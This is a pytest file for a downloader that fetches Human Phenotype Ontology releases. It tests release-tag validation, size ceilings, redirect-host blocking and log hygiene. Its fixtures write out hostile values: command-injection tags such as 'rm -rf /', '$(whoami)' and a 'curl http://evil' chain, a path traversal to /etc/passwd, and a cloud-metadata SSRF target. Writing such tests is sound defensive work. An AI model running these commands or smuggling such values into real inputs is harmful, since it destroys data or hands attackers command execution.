"""Tests for hpo_link.ingest.downloader."""

from __future__ import annotations

from pathlib import Path

import httpx
import pytest
import respx
from structlog.testing import capture_logs

from hpo_link.constants import GITHUB_RELEASES_LATEST_URL, RELEASE_METADATA_MAX_BYTES
from hpo_link.exceptions import DownloadError
from hpo_link.ingest.downloader import (
    download_file,
    resolve_latest_version,
    validate_release_version,
)

# Upstream is attacker-influenceable: the GitHub release tag is chosen by whoever
# publishes the HPO release. A resolved version flows into a privileged
# contents-write workflow (build-data.yml) and into the OBO PURL request path, so
# it MUST be pinned to the exact ISO date grammar HPO ships (e.g. 2026-06-06).
_HOSTILE_TAGS = [
    "v1.0.0; rm -rf /",
    "$(whoami)",
    "`id`",
    "2026-06-06 && curl http://evil",
    "2026-06-06\nrm -rf /",
    "../../etc/passwd",
    "2026-06-06/../../../etc",
    "2026_06_06",
    "26-6-6",
    "2026-06-06extra",
    "2026-06-06 ",
    "",
    "vvvvv",
]


def _settings(tmp_path: Path) -> object:
    """Minimal ServerSettings pointing at tmp_path (mirrors test_builder)."""
    from hpo_link.config import HPODataConfig, ServerSettings

    return ServerSettings.model_construct(data=HPODataConfig(data_dir=tmp_path))


@respx.mock
def test_resolve_latest_version() -> None:
    respx.get(GITHUB_RELEASES_LATEST_URL).mock(
        return_value=httpx.Response(200, json={"tag_name": "v2026-06-06"})
    )
    with httpx.Client() as c:
        assert resolve_latest_version(c) == "2026-06-06"


def test_data_config_separates_manifest_and_release_metadata_ceilings() -> None:
    """Our own manifest is tiny; a GitHub release document grows with its assets."""
    from hpo_link.config import HPODataConfig

    assert HPODataConfig().max_manifest_bytes == 131072
    assert HPODataConfig().max_release_metadata_bytes == RELEASE_METADATA_MAX_BYTES


@pytest.mark.parametrize("size", [131073, RELEASE_METADATA_MAX_BYTES])
@respx.mock
def test_resolve_latest_version_accepts_metadata_up_to_the_ceiling(size: int) -> None:
    """Upstream release metadata outgrew 128 KiB in December 2026 and broke the data build."""
    body = b'{"tag_name":"v2026-06-23"}'
    response = body + (b" " * (size - len(body)))
    respx.get(GITHUB_RELEASES_LATEST_URL).mock(
        return_value=httpx.Response(200, stream=httpx.ByteStream(response))
    )

    with httpx.Client() as client:
        assert resolve_latest_version(client) == "2026-06-23"


@respx.mock
def test_resolve_latest_version_rejects_metadata_larger_than_the_ceiling() -> None:
    """The streamed ceiling rejects the first byte beyond the exact limit."""
    body = b'{"tag_name":"v2026-06-23"}'
    response = body + (b" " * (RELEASE_METADATA_MAX_BYTES + 1 - len(body)))
    respx.get(GITHUB_RELEASES_LATEST_URL).mock(
        return_value=httpx.Response(200, stream=httpx.ByteStream(response))
    )

    with (
        httpx.Client() as client,
        pytest.raises(DownloadError, match=f"exceeded {RELEASE_METADATA_MAX_BYTES} bytes"),
    ):
        resolve_latest_version(client)


@respx.mock
def test_resolve_latest_version_rejects_oversized_content_length_before_reading() -> None:
    """A declared over-limit metadata body is rejected before parsing or streaming."""
    respx.get(GITHUB_RELEASES_LATEST_URL).mock(
        return_value=httpx.Response(
            200,
            headers={"Content-Length": str(RELEASE_METADATA_MAX_BYTES + 1)},
            content=b'{"tag_name":"v2026-06-23"}',
        )
    )

    with (
        httpx.Client() as client,
        pytest.raises(DownloadError, match=f"Content-Length {RELEASE_METADATA_MAX_BYTES + 1}"),
    ):
        resolve_latest_version(client)


def test_validate_release_version_accepts_iso_date() -> None:
    assert validate_release_version("2026-06-06") == "2026-06-06"


@pytest.mark.parametrize("tag", _HOSTILE_TAGS)
def test_validate_release_version_rejects_hostile(tag: str) -> None:
    """A version failing the strict ISO-date grammar is rejected pre-output."""
    with pytest.raises(DownloadError):
        validate_release_version(tag)


@respx.mock
def test_resolve_latest_version_rejects_shell_metacharacters() -> None:
    """A hostile release tag never reaches GITHUB_OUTPUT / the PURL path."""
    respx.get(GITHUB_RELEASES_LATEST_URL).mock(
        return_value=httpx.Response(200, json={"tag_name": "v2026-06-06; rm -rf /"})
    )
    with httpx.Client() as c, pytest.raises(DownloadError):
        resolve_latest_version(c)


@respx.mock
def test_resolve_latest_version_rejects_command_substitution() -> None:
    respx.get(GITHUB_RELEASES_LATEST_URL).mock(
        return_value=httpx.Response(200, json={"tag_name": "$(whoami)"})
    )
    with httpx.Client() as c, pytest.raises(DownloadError):
        resolve_latest_version(c)


@respx.mock
def test_download_file_logs_basename_not_full_path_or_url(tmp_path: Path) -> None:
    """Guard (PII/path hygiene): the 'downloading' event logs the filename only.

    The full local path (deployment-layout disclosure) and the source URL must
    not appear in structured log fields.
    """
    url = "https://purl.obolibrary.org/obo/hp/releases/2026-06-06/hp.json"
    dest = tmp_path / "hp.json"
    respx.get(url).mock(return_value=httpx.Response(200, content=b"{}"))

    with httpx.Client() as client, capture_logs() as logs:
        download_file(
            client,
            url,
            dest,
            force=True,
            cached_validators={},
            config=_settings(tmp_path),  # type: ignore[arg-type]
        )

    downloading = [e for e in logs if e.get("event") == "downloading"]
    assert downloading, f"no 'downloading' event captured: {logs}"
    event = downloading[0]
    assert event.get("file") == "hp.json"
    # Neither the full local path nor the source URL may leak into log fields.
    assert str(dest) not in str(event)
    assert url not in str(event)


@respx.mock
def test_purl_chain_allows_github_asset_host(tmp_path: Path) -> None:
    purl = "https://purl.obolibrary.org/obo/hp/releases/2026-06-06/hp.json"
    github = "https://github.com/obophenotype/human-phenotype-ontology/releases/download/v1/hp.json"
    asset = "https://release-assets.githubusercontent.com/asset?id=1"
    respx.get(purl).mock(return_value=httpx.Response(302, headers={"Location": github}))
    respx.get(github).mock(return_value=httpx.Response(302, headers={"Location": asset}))
    respx.get(asset).mock(return_value=httpx.Response(200, content=b"{}"))
    cfg = _settings(tmp_path)
    cfg.data.max_source_bytes = 8  # type: ignore[attr-defined]

    with httpx.Client(follow_redirects=False) as client:
        result = download_file(
            client,
            purl,
            tmp_path / "hp.json",
            force=True,
            cached_validators={},
            config=cfg,  # type: ignore[arg-type]
        )

    assert result.path == tmp_path / "hp.json"
    assert result.path.read_bytes() == b"{}"


@respx.mock
def test_purl_chain_blocks_intermediate_host_before_request(tmp_path: Path) -> None:
    purl = "https://purl.obolibrary.org/start"
    blocked_url = "https://169.254.169.254/latest/meta-data"
    blocked = respx.get(blocked_url).mock(return_value=httpx.Response(200))
    respx.get(purl).mock(return_value=httpx.Response(302, headers={"Location": blocked_url}))

    with (
        httpx.Client(follow_redirects=False) as client,
        pytest.raises(DownloadError, match="not allowed"),
    ):
        download_file(
            client,
            purl,
            tmp_path / "hp.json",
            force=True,
            cached_validators={},
            config=_settings(tmp_path),  # type: ignore[arg-type]
        )

    assert blocked.called is False


@respx.mock
def test_source_stream_limit_preserves_existing_file(tmp_path: Path) -> None:
    url = "https://purl.obolibrary.org/source"
    destination = tmp_path / "hp.json"
    destination.write_bytes(b"old-valid")
    cfg = _settings(tmp_path)
    cfg.data.max_source_bytes = 8  # type: ignore[attr-defined]
    respx.get(url).mock(
        return_value=httpx.Response(
            200,
            headers={"Content-Length": "1"},
            content=b"123456789",
        )
    )

    with (
        httpx.Client(follow_redirects=False) as client,
        pytest.raises(DownloadError, match="exceeded 8 bytes"),
    ):
        download_file(
            client,
            url,
            destination,
            force=True,
            cached_validators={},
            config=cfg,  # type: ignore[arg-type]
        )

    assert destination.read_bytes() == b"old-valid"
    assert list(tmp_path.glob("*.download.tmp")) == []


@respx.mock
def test_missing_local_file_is_refetched_despite_cached_validators(tmp_path: Path) -> None:
    """A 304 for a deleted file would leave the build without that source for good."""
    url = "https://purl.obolibrary.org/source"

    def answer(request: httpx.Request) -> httpx.Response:
        conditional = "If-None-Match" in request.headers
        return httpx.Response(304) if conditional else httpx.Response(200, content=b"{}")

    respx.get(url).mock(side_effect=answer)
    with httpx.Client(follow_redirects=False) as client:
        result = download_file(
            client,
            url,
            tmp_path / "genes_to_disease.txt",
            force=False,
            cached_validators={"etag": '"v1"', "last_modified": None},
            config=_settings(tmp_path),  # type: ignore[arg-type]
        )

    assert result.not_modified is False
    assert result.path is not None and result.path.exists()
